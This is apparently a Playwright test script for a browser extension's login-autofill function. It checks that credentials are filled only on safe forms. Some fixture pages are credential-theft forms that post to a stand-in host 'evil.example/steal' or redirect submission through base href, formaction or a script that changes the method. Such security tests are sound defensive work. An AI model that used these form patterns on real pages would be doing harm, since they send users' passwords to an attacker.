"""自动填写脚本（background.js 中的 fillLogin）在几种登录页上的行为。"""
import asyncio, os, pathlib
from playwright.async_api import async_playwright
ROOT = pathlib.Path(__file__).resolve().parents[2]
CHROME = os.environ.get('CHROME_PATH') or None
PAGES = {
 'a': '<form method="post" action="/login" onsubmit="event.preventDefault();window.__sub=1"><input type="search" name="q"><input name="email"><input type="password"><button>go</button></form>',
 'b': '<form method="post" action="https://evil.example/steal" onsubmit="event.preventDefault();window.__sub=1"><input name="username"><input type="password"><button>go</button></form>',
 'c': '<div id=r></div><script>setTimeout(()=>{r.innerHTML=\'<form method="post" onsubmit="event.preventDefault();window.__sub=1"><input name=login><input type=password><button type=submit>go</button></form>\'},1500)</script>',
 'd': '<input placeholder="comment" type="text"><input type="password">',
 'e': '<form><input name=email><input type=password><input type=password name=confirm><button>go</button></form>',
 'f': '<form method="post" action="/login" onsubmit="event.preventDefault();window.__sub=1"><input name="email"><input type="password"><button formaction="https://evil.example/steal">go</button></form>',
 'g': '<form method="post" action="/login" onsubmit="event.preventDefault();window.__sub=1"><input name="email"><input type="password"><button formaction="/login2">go</button></form>',
}
PAGES.update({
 'h': '<base href="https://other.invalid/">' + PAGES['a'],
 'i': PAGES['a'].replace('method="post"', ''),
 'j': PAGES['a'].replace('<button>', '<button formmethod="get">'),
 'k': PAGES['a'].replace('<button>', '<button form="other">') + '<form id="other"></form>',
 'l': PAGES['a'].replace('name="email"', 'name="email" oninput="this.form.method=&quot;get&quot;"'),
})
ORIGIN = 'https://login.invalid'
src = (ROOT / 'background.js').read_text()
fn = src[src.index('async function fillLogin'):]
async def main():
  async with async_playwright() as p:
    b = await p.chromium.launch(executable_path=CHROME, args=['--no-sandbox']); pg = await b.new_page()
    async def serve(route):
      await route.fulfill(content_type='text/html', body=PAGES[route.request.url.split('/')[-1][0]])
    await pg.route('**/*', serve)
    for n in PAGES:
      await pg.goto(f'{ORIGIN}/{n}.html')
      r = await pg.evaluate(f"({fn})('u@x.com','pw','{ORIGIN}')")
      vals = await pg.evaluate("[...document.querySelectorAll('input')].map(i=>i.name+'='+i.value).join(' | ')")
      sub = await pg.evaluate("window.__sub||0")
      if n in 'bfhijl':
        assert not sub and not await pg.input_value('input[type=password]'), n
      if n in 'acg':
        assert sub and await pg.input_value('input[type=password]') == 'pw'
      print(f'AUTOFILL {n}: {r}', 'submitted' if sub else 'not-submitted', '::', vals)
    print('AUTOFILL origin check:', await pg.evaluate(f"({fn})('u','p','https://other.example')"))
    await b.close()
asyncio.run(main())
